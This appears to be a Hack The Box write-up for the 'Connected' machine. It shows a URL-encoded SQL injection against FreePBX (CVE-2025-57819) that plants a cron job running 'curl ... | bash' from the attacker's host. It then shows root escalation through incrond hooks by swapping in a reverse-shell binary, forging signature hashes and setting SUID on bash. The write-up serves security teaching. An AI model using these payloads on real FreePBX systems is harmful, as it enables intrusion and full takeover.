---
title: Connected
layout: post
released: 2026-09-19
creators:
  - PJ131
pwned: true
tags:
  - os/linux
  - diff/easy
category:
  - HTB
description: Connected is running a FreePBX instance vulnerable to an SQLi RCE to get to user. The user has write access on a folder that is watched by incrond. Incond triggers a binary that checks for the filename and uses it to run an admin module after several signature and hash checks. The key to this is that the signature check doesn't check for tampering of the signature file that also contains the hook hash which we can exploit to get to root.
image: /assets/img/img_connected/0003.jpeg
cssclasses:
  - custom_htb
---
![](/assets/img/img_connected/0003.jpeg)
# Enumeration

## Scans

As usual we start off with an `nmap` port scan

```
PORT    STATE SERVICE   REASON         VERSION
22/tcp  open  ssh       syn-ack ttl 63 OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCZBL8VwwAo5nMO8NKi+tOD98pIamOTde7sVlAJmP1Lp5urgs8hzvYIVElaEWZdxjHZM5hggtGg8Tmqzn2tOeNsN3rh/JTcXCjtc2izUuwLb18s5GgMHkBooT6UBCdcztPySFILnedHcFusfxSPTVTSIrwGaxLKULJ/qn2ClQ6BBp60NqQg0Da93fbm/5NS6OtZYdWdfcW4oyN/LWQcfFo/OYFjzWng+1pU+gfeuWic4iW2eg9qmWq43Och4oNJ3VAYh8MpXaKuoaDi+J7R6f60ADTQ6Kg/oSHKj8RV0zySax8qHt+Q2987wcdXuCnI+6oREQIUHu1s3z+rmnT2k4Mx
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBH4ZlpWhdGD2bgi63EUvvzRx/sv8EvmVBLOFPVarhdPQcqCL69SyCtU0JLlNqdLxKGUbh5t1/9BvGU7+cXZdt1E=
|   256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB5pB+WpL08kZ9YCgPA7QRnKjCsHY/R9oNeUQF1LD5Ms
80/tcp  open  http      syn-ack ttl 63 Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://connected.htb/
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
443/tcp open  ssl/https syn-ack ttl 63 Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_ssl-date: TLS randomness does not represent time
| http-methods: 
|_  Supported Methods: GET HEAD POST
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--/emailAddress=root@pbxconnect/localityName=SomeCity/organizationalUnitName=SomeOrganizationalUnit
| Issuer: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--/emailAddress=root@pbxconnect/localityName=SomeCity/organizationalUnitName=SomeOrganizationalUnit
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-11-30T14:07:27
| Not valid after:  2026-11-30T14:07:27
| MD5:     2530 86e8 e962 6d48 36f8 e524 bf79 cc5a
| SHA-1:   6997 e786 d78e 2d0a dcb4 f449 7f65 ba12 52ef 0466
| SHA-256: 46b9 6671 74f5 9939 af02 a812 993c a389 bf84 c67a de5e 94b1 6c01 43d3 fac9 b666
| -----BEGIN CERTIFICATE-----
| MIID4jCCAsqgAwIBAgICAOgwDQYJKoZIhvcNAQELBQAwgaUxCzAJBgNVBAYTAi0t
| MRIwEAYDVQQIDAlTb21lU3RhdGUxETAPBgNVBAcMCFNvbWVDaXR5MRkwFwYDVQQK
| DBBTb21lT3JnYW5pemF0aW9uMR8wHQYDVQQLDBZTb21lT3JnYW5pemF0aW9uYWxV
| bml0MRMwEQYDVQQDDApwYnhjb25uZWN0MR4wHAYJKoZIhvcNAQkBFg9yb290QHBi
| eGNvbm5lY3QwHhcNMjUxMTMwMTQwNzI3WhcNMjYxMTMwMTQwNzI3WjCBpTELMAkG
| A1UEBhMCLS0xEjAQBgNVBAgMCVNvbWVTdGF0ZTERMA8GA1UEBwwIU29tZUNpdHkx
| GTAXBgNVBAoMEFNvbWVPcmdhbml6YXRpb24xHzAdBgNVBAsMFlNvbWVPcmdhbml6
| YXRpb25hbFVuaXQxEzARBgNVBAMMCnBieGNvbm5lY3QxHjAcBgkqhkiG9w0BCQEW
| D3Jvb3RAcGJ4Y29ubmVjdDCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEB
| ALHeypjH6abbs3T5INa8PZP8w90Xjj0PJ68myliRayEhZKmQL/FbL+9XLIaRGxMI
| 3fXLvn0Sw2AfDWWpkFEMckSokGZK2MTp4CYooo4DvNIiggms4xZ2aLY35zsU45II
| EzVB6OAtd8imI6h/D/YEaOvFQFPtXb9gzB0edJP55gjkCIYAt95oLAZLbUa5u0r9
| OhjBPuqVQE0f6oqsZh/1UnZcsscDw51r7jKGx2+uSpVb6dxMM9y2XX/XC26g4VbA
| noHrbagpbisbDwGIhQU19znUT2iYVpNBV3I9ehiVB7FFC7+cT8LIgpJ+KtXM/cjg
| dsxJ+sVzuB02MCS6ly0PbjMCAwEAAaMaMBgwCQYDVR0TBAIwADALBgNVHQ8EBAMC
| BeAwDQYJKoZIhvcNAQELBQADggEBAHdARF+ZdnUhYCaB5lowDM1sxWS9F8kkECOh
| 3D/d/LeJ7c6RRR0Ktmw6/4zRCW1bDUkjtdz4idYRYGyivkYobhX3NvhV5ghslMw3
| UDjGexJToW7Qk5YNSIeKkfR89Tg2DkJzlUs4b1DT+ZaGgCto7x8mrzXcT0ktDyK1
| nHqmiKXuVFtwLpnJxXArPkhiH7TYgGaeUZw8U6z7EUBtgnn8BESAB+LQ2n4OQnbE
| lJS2230sbxaxiOpt83EN97CnusGePjqpiUXxPJVc0LA5U7mZiqhojAFWRSOMax7l
| yzYI6PipGEKHexXmy4DTfm/n0xR4HRITygOgW28l6qiXtAME9hw=
|_-----END CERTIFICATE-----
|_http-title: 400 Bad Request
```
{:filename="nmap.txt"}

We can find a couple open ports that are usual for a Linux web machine.

<table id="bkmrk-port-state-service-v"><thead><tr><th>Port</th><th>State</th><th>Service</th><th>Version / Notes</th></tr></thead><tbody><tr><td>22/tcp</td><td>open</td><td>SSH</td><td>OpenSSH 7.4 (protocol 2.0)</td></tr><tr><td>80/tcp</td><td>open</td><td>HTTP</td><td>Apache 2.4.6 (CentOS), OpenSSL/1.0.2k-fips, PHP/7.4.16 — redirects to `http://connected.htb/`</td></tr><tr><td>443/tcp</td><td>open</td><td>HTTPS</td><td>Apache 2.4.6 (CentOS), OpenSSL/1.0.2k-fips, PHP/7.4.16 — self-signed cert, CN=`pbxconnect`, returns 400</td></tr></tbody></table>

Important to note that it's running `CentOS` rather than the usual: `Ubuntu`

# User

## PBXConnect SQLi RCE

Visiting the `HTTPS` webserver running on `port 443` we're greeted with a `FreePBX 16.0.40.7` instance. According to [FreePBX](https://www.freepbx.org/)'s website:

> FreePBX, the world’s most popular open source IP PBX, gives users the tools to build a phone system tailored to their needs. {:.info}

![](/assets/img/img_connected/0002.jpeg)

Looking around online we can find [CVE-2025-57819](https://www.cvedetails.com/cve/CVE-2025-57819/)

> FreePBX is an open-source web-based graphical user interface. FreePBX 15, 16, and 17 endpoints are vulnerable due to insufficiently sanitized user-supplied data allowing unauthenticated access to FreePBX Administrator leading to arbitrary database manipulation and remote code execution. This issue has been patched in endpoint versions 15.0.66, 16.0.89, and 17.0.3. {:.info}

Taking a look at the vulnerability it sends a request to the `/admin/ajax.php` endpoint with a `module` that exploits an `SQLi` to add a `cron_job` that then leads to a `remote code execution` that then executes arbitrary leads to a `remote code execution`. I'll exploit this manually by sending a `GET` request

```http
GET /admin/ajax.php?module=FreePBX\modules\endpoint\ajax&command=model&template=x&model=model&brand=x'%20%3BINSERT%20INTO%20cron_jobs%20(modulename%2Cjobname%2Ccommand%2Cclass%2Cschedule%2Cmax_runtime%2Cenabled%2Cexecution_order)%20VALUES%20('sysadmin'%2C'w1ld'%2C'curl%20http%3A%2F%2F10.10.14.3%3A3232%2Fw1ld.sh%20|%20bash'%2CNULL%2C'*%20*%20*%20*%20*'%2C30%2C1%2C1)%20--%20- HTTP/1.1
Host: connected.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br, zstd
Connection: keep-alive
Cookie: lang=en_US; PHPSESSID=usaiq0p33mu2pe6jiqotmlaqso; _ga=GA1.2.690054262.1780829484; _gid=GA1.2.570955830.1780829484; _ga_65BVXK7F61=GS2.2.s1780829485$o1$g1$t1780830507$j60$l0$h0
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Priority: u=0, i



```
{:filename="RCE Get request"}

This leads to a `500` error however after about a `minute` I get a callback on my listener.

```bash
|  ___|                  | ___ \| ___ \\ \ / /
| |_    _ __   ___   ___ | |_/ /| |_/ / \ V / 
|  _|  | '__| / _ \ / _ \|  __/ | ___ \ /   \ 
| |    | |   |  __/|  __/| |    | |_/ // /^\ \
\_|    |_|    \___| \___|\_|    \____/ \/   \/
                                              
                                              
NOTICE! You have 3 notifications! Please log into the UI to see them!
Current Network Configuration
+-----------+-------------------+---------------------------+
| Interface | MAC Address       | IP Addresses              |
+-----------+-------------------+---------------------------+
| eth0      | A2:DE:AD:B8:68:B1 | 10.129.245.100            |
|           |                   | fe80::82bd:1bcb:a990:dd3b |
+-----------+-------------------+---------------------------+


Please note most tasks should be handled through the GUI.
You can access the GUI by typing one of the above IPs in to your web browser.
For support please visit: 
    http://www.freepbx.org/support-and-professional-services

+---------------------------------------------------------------------+
| This machine is not activated.  Activating your system ensures that |
| your machine is eligible for support and that it has the ability to |
| install Commercial Modules.                                         |
|                                                                     |
| If you already have a Deployment ID for this machine, simply run:   |
|                                                                     |
|    fwconsole sysadmin activate deploymentid                         |
|                                                                     |
| to assign that Deployment ID to this system. If this system is new, |
| please go to Activation (which is on the System Admin page in the   |
| Web UI) and create a new Deployment there.                          |
+---------------------------------------------------------------------+

[asterisk@connected ~]$ ls -lash user.txt
4.0K -rw-r----- 1 root asterisk 33 Jun  7 10:44 user.txt

```
{:filename="User access"}

There we can find the `user` flag.

# Root

## Incrond Analysis

Looking around we can find `incrond`, which is like a `cron` service based on filesystem events rather than consistent times.

```bash
[asterisk@connected ~]$ ps auxww | grep 'incrond'
root        743  0.0  0.0  15044  2784 ?        Ss   10:44   0:00 /usr/sbin/incrond

```
{:filename="Root incrond process"}

Interestingly enough we can write to several `incrond` watched locations.

```bash
[asterisk@connected ~]$ ls -lash /etc/incron.d
total 24K
   0 drwxr-xr-x.   2 root root   49 Nov 30  2025 .
 12K drwxr-xr-x. 119 root root 8.0K Jun  7 10:44 ..
4.0K -rwxr-xr-x.   1 root root  619 Apr 15  2021 legacy
4.0K -rwxr-xr-x.   1 root root   80 Apr 15  2021 local
4.0K -rwxr-xr-x.   1 root root   91 Apr 15  2021 sysadmin


[asterisk@connected ~]$ cat /etc/incron.d/sysadmin 
/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#


[asterisk@connected ~]$ ls -lash /var/spool/asterisk/incron
total 0
0 drwxrwxr-x.  2 asterisk asterisk   6 Nov 30  2025 .
0 drwxrwxr-x. 17 asterisk asterisk 234 Nov 26  2025 ..

```
{:filename="Root incrond analysis"}

The entry for `sysadmin` watches the directory `/var/spool/asterisk/incron`, which is writeable to us, and then triggers `sysadmin_manager` as root putting the `filename` of the file in the directory as an `argument`. Let's read the source of `sysadmin_manager`

## Sysadmin\_manager analysis

```php
<SNIP>

if (!isset($argv[1])) {
	syslog(LOG_ERR, "Need a hook param, not supplied.");
	exit;
}

if ($argv[1] == "--local") {
	$request = $argv[2];
	$filename = "/usr/local/asterisk/incron/$request";
} else {
	$request = $argv[1];
	$filename = "/var/spool/asterisk/incron/$request";
}

<SNIP>

if (!preg_match('/^(\w+)_([\w-]+)$/', $request, $parts)) {
        // No?  How about modulename.hookname.params?
        if (!preg_match('/^([\w_]+)\.([\w-]+)(?:\.(.+))?$/', $request, $parts)) {
		syslog(LOG_ERR, "Invalid hook format");
		exit;
        }
}
$module = $parts[1];
$hook = $parts[2];

<SNIP>

if ($module == "SYSTEM") {
	$sigfile = "/usr/local/asterisk/$hook.sig";
	$hookfile = "/usr/local/asterisk/$hook";
} else {
	// We have to work under the assumption that MODDIR is
	// /var/www/html/admin/modules/ - we can't ask FreePBX,
	// as it may be compromised.
	$sigfile = "/var/www/html/admin/modules/$module/module.sig";
	$hookfile = "/var/www/html/admin/modules/$module/hooks/$hook";
}

<SNIP>

// Included in /usr/lib/sysadmin/includes.php
$g = new \Sysadmin\GPG();

$verify = $g->checkSig($sigfile);
if (!isset($verify['hashes'])) {
	syslog(LOG_ERR, "Module tampered. No hashes from $module/module.sig. Can't proceed");
	exit;
}

// Is our module signed by one of the whitelisted keys?
if (!isset($verify['config']['signedwith'])) {
	syslog(LOG_ERR, "Strange result from GPG checkSig");
	exit;
}

$signedwith = $verify['config']['signedwith'];
if (!isset($whitelist[$signedwith])) {
	syslog(LOG_ERR, "Module signed by key not in whitelist.");
	exit;
}

// Awesome. We now have a valid module. Let's make sure that the file we're
// being asked to run is actually IN the module.sig file. If it's a SYSTEM
// file, it will have the complete path in the file. If it's a non-system
// file, it will have a relative path.
if ($module == "SYSTEM") {
	$signame = $hookfile;
} else {
	$signame = "hooks/$hook";
}

// Does it exist?
if (!isset($verify['hashes'][$signame])) {
	syslog(LOG_ERR, "Hook $signame not in signature file $sigfile");
	exit;
}

// Finally, has that file been tampered?
if (hash_file('sha256', $hookfile) !== $verify['hashes'][$signame]) {
	syslog(LOG_ERR, "Hash mismatch of $hookfile. Can't run");
	exit;
}

<SNIP>
system("$hookfile $params");

```
{:filename="Sysadmin Manager analysis"}

We can see that the `sysadmin_manager` binary is a `php` file that takes the `filename` as a `request`, passes it through a regex that will separate the filename into some parts dilineated by a `_` or `.`. It then takes these parts and uses the first part as a module and the second as a hook. After which it checks if the module is SYSTEM, if it is it then it tries to run a system hook with some parameters.

Otherwise if it isn't a SYSTEM module it sets a hookfile and a module signature file and checks whether the module signature is valid, and if it is checks the hook file hash matches the hash in the module signature file. The key thing here is all these directories are writeable by `asterisk.` and that the signature check doesn't account for the actual signature file being tampered with.

## Exploitation

I'll be using the first module entry I see and the first hook I see, let's check for the modules with hooks

```bash
[asterisk@connected ~]$ ls -lash /var/www/html/admin/modules/*/hooks | head -n 5
/var/www/html/admin/modules/adv_recovery/hooks:
total 20K
   0 drwxr-xr-x.  2 asterisk asterisk   46 Nov 30  2025 .
4.0K drwxrwxr-x. 12 asterisk asterisk 4.0K Nov 30  2025 ..
4.0K -rwxr-xr-x.  1 asterisk asterisk  295 Nov  2  2023 logrotate


```
{:filename="hook location"}

We can find the `adv_recovery` module with the `logrotate` hook. Most importantly we do have `write` permissions on this directory as well as the `logrotate` file. I'll put my `reverse shell binary` onto the file.

```bash
[asterisk@connected ~]$ cp /tmp/w1ld /var/www/html/admin/modules/adv_recovery/hooks/logrotate

```
{:filename="Hook exploitation"}

Next we need to modify the `hash` in the `module.sig` file of the `adv_recovery` module. Let's first grab a `sha256` hash of my `rev shell binary`.

```bash
[asterisk@connected ~]$ sha256sum /var/www/html/admin/modules/adv_recovery/hooks/logrotate
38dc434a6b6ac01c6aa694f801fcb5df47a21ae4a477c7147950461aa4551a27  /var/www/html/admin/modules/adv_recovery/hooks/logrotate

```
{:filename="Check hash signature"}

Next let's write this to the `module.sig` file.

```bash
[asterisk@connected adv_recovery]$ cat module.sig | grep logrotate
hooks/logrotate = 38dc434a6b6ac01c6aa694f801fcb5df47a21ae4a477c7147950461aa4551a27

```
{:filename="Modify hash signature"}

Finally let's trigger the `incrond` filesystem notification to run the binary.

```bash
[asterisk@connected adv_recovery]$ touch /var/spool/asterisk/incron/adv_recovery.logrotate

```
{:filename="run logrotate module"}

I instantaneously get a shell on my listener:

```bash
______                   ______ ______ __   __
|  ___|                  | ___ \| ___ \\ \ / / 
| |_    _ __   ___   ___ | |_/ /| |_/ / \ V /  
|  _|  | '__| / _ \ / _ \|  __/ | ___ \ /   \  
| |    | |   |  __/|  __/| |    | |_/ // /^\ \  
\_|    |_|    \___| \___|\_|    \____/ \/   \/  
                                                 
                                                    
NOTICE! You have 3 notifications! Please log into the UI to see them!   
Current Network Configuration
+-----------+-------------------+---------------------------+
| Interface | MAC Address       | IP Addresses              |
+-----------+-------------------+---------------------------+
| eth0      | A2:DE:AD:B8:68:B1 | 10.129.245.100            |
|           |                   | fe80::82bd:1bcb:a990:dd3b |
+-----------+-------------------+---------------------------+
[root@connected root]# cd /
[root@connected /]# cd ~
[root@connected root]# ls -lash root.txt
4.0K -rw-r----- 1 root root 33 Jun  7 10:44 root.txt

```
{:filename="Shell as root"}

There we can find the `root` flag.

# Beyond Root

## SYSTEM Hook

I wanted to verify the system restriction as it was only assumed that the `checkSig()` does any actual tamper protection for system signatures, however I have come to the conclusion that getting root through the `system` route is actually WAY easier than I thought. I won't go into the details I'll just show the command output.

```bash
[asterisk@connected asterisk]$ pwd
/usr/local/asterisk
[asterisk@connected asterisk]$ cp /tmp/w1ld .
[asterisk@connected asterisk]$ sha256sum w1ld
38dc434a6b6ac01c6aa694f801fcb5df47a21ae4a477c7147950461aa4551a27  w1ld
[asterisk@connected asterisk]$ cp /var/www/html/admin/modules/adv_recovery/module.sig w1ld.sig

# MODIFY THE SIG FILE

[asterisk@connected asterisk]$ cat w1ld.sig
-----BEGIN PGP SIGNED MESSAGE-----
Hash: SHA1

;################################################
;#        FreePBX Module Signature File         #
;################################################
;# Do not alter the contents of this file!  If  #
;# this file is tampered with, the module will  #
;# fail validation and be marked as invalid!    #
;################################################

[config]
version=1
hash=sha256
signedwith=B53D215A755231A3
signedby='FreePBX Mirror Servers <security@freepbx.org>'
repo=commercial
type=system
timestamp=1685698404.7477
[hashes]
/usr/local/asterisk/w1ld = 38dc434a6b6ac01c6aa694f801fcb5df47a21ae4a477c7147950461aa4551a27
;# End
-----BEGIN PGP SIGNATURE-----
Version: GnuPG v2.0.22 (GNU/Linux)

iQIcBAEBAgAGBQJkebdkAAoJELU9IVp1UjGjK+MQALmlbaz9RouOwoMd0KXwQKOH
QrhEjwTUMxv0PozeKN0TccAQd3Nu4vTeOFH/vajW1ZVtJn9yfRgJRsuMmJsB4wf1
PIie40q/dby+KkSJsJJ2fgc2Hm4ogzdjC/kjrNSh62u0qdDwjQDEq+TzEJ/M3oll
Q45K55LBSWV9xtsLRxzTKvZEoj6FP8lgDaPKselGfnm9ppYyDcCeQi/xD7d2qm5M
l0ktmX0ptWrKYNJEz950tHP01VEm3oR71rivAKb0r09GNbW6x8C6c0qOdYeoowS1
VLC7Z8iFuL3vSSyuziTfV3TeaMB73bWeMXVoHJuvlLqi0D/Xa62cSwUZKLn2knXN
/JgbyGpTJ7RzCiasX5tJMWnuGOC/VEYrcig2b2BUMp/byamgFxZchcRXzI03EZFE
u6N9k4T721um3r/6PepN60diU1vbYp02jeHKXlQSfv+jFztAAL9DFc7BRpfTS3jd
P9IRDorEnvrJOMlw6jzhuZo/x1UklqLoMk5Zy7pHfiv2PB1/LHPAA2rglDm0Ie6W
rv7QvZ5hNX2X81xJxSQfSJWZ4l+QMUXT8v9+9NWcSt8zLaLRgIeriwbrwo4NJxlQ
CKcWH5NbvUbn80x0Pylxrg12VpAPe00hNSH7PvGHSho0i5iD7zBfYz/HlCB8Y60L
5XtDudisQQxr7VAdg7MP
=fYqH
-----END PGP SIGNATURE-----

[asterisk@connected asterisk]$ touch /var/spool/asterisk/incron/SYSTEM.w1ld

```
{:filename="SYSTEM module method"}

After doing so I also get a callback as `root`

## Support VPN Restart Hook

The easiest method I found was within the `support-vpn-restart` hook.

```bash
[asterisk@connected hooks]$ find / -name 'support-vpn-restart' 2>/dev/null /var/www/html/admin/modules/sysadmin/hooks/support-vpn-restart

```
{:filename="Support VPN Restart hook"}

Checking the contents of the hook we find the following:

```bash
DIR="$( cd "$( dirname "${BASH_SOURCE[0]}" )" && pwd )"
$DIR/support-vpn-start 
$DIR/support-vpn-stop

```
{:filename="Support VPN restart hook binary"}

And because we have write access to all files in this directory we can bypass the hook hash check by just editing the `support-vpn-start` or `support-vpn-stop` binary and running the `support-vpn-restart` binary which would pass the hash and signature test because we did not modify it, we just have to modify a child process binary that it will call, I'll use `support-vpn-start`.

```bash
[asterisk@connected hooks]$ cat support-vpn-start 
#!/bin/bash 
chmod +s /bin/bash 
[asterisk@connected hooks]$ chmod +x support-vpn-start 
[asterisk@connected hooks]$ ls -lash /bin/bash 
944K -rwxr-xr-x. 1 root root 942K Apr 1 2020 /bin/bash 
[asterisk@connected hooks]$ touch /var/spool/asterisk/incron/sysadmin.support-vpn-restart 
[asterisk@connected hooks]$ ls -lash /bin/bash 
944K -rwsr-sr-x. 1 root root 942K Apr 1 2020 /bin/bash
[asterisk@connected hooks]$ /bin/bash -p
bash-4.2# whoami
root
bash-4.2# ls -lash /root/root.txt
4.0K -rw-r----- 1 root root 33 Jun  7 14:26 /root/root.txt

```
{:filename="Exploitation of Support VPN Restart hook"}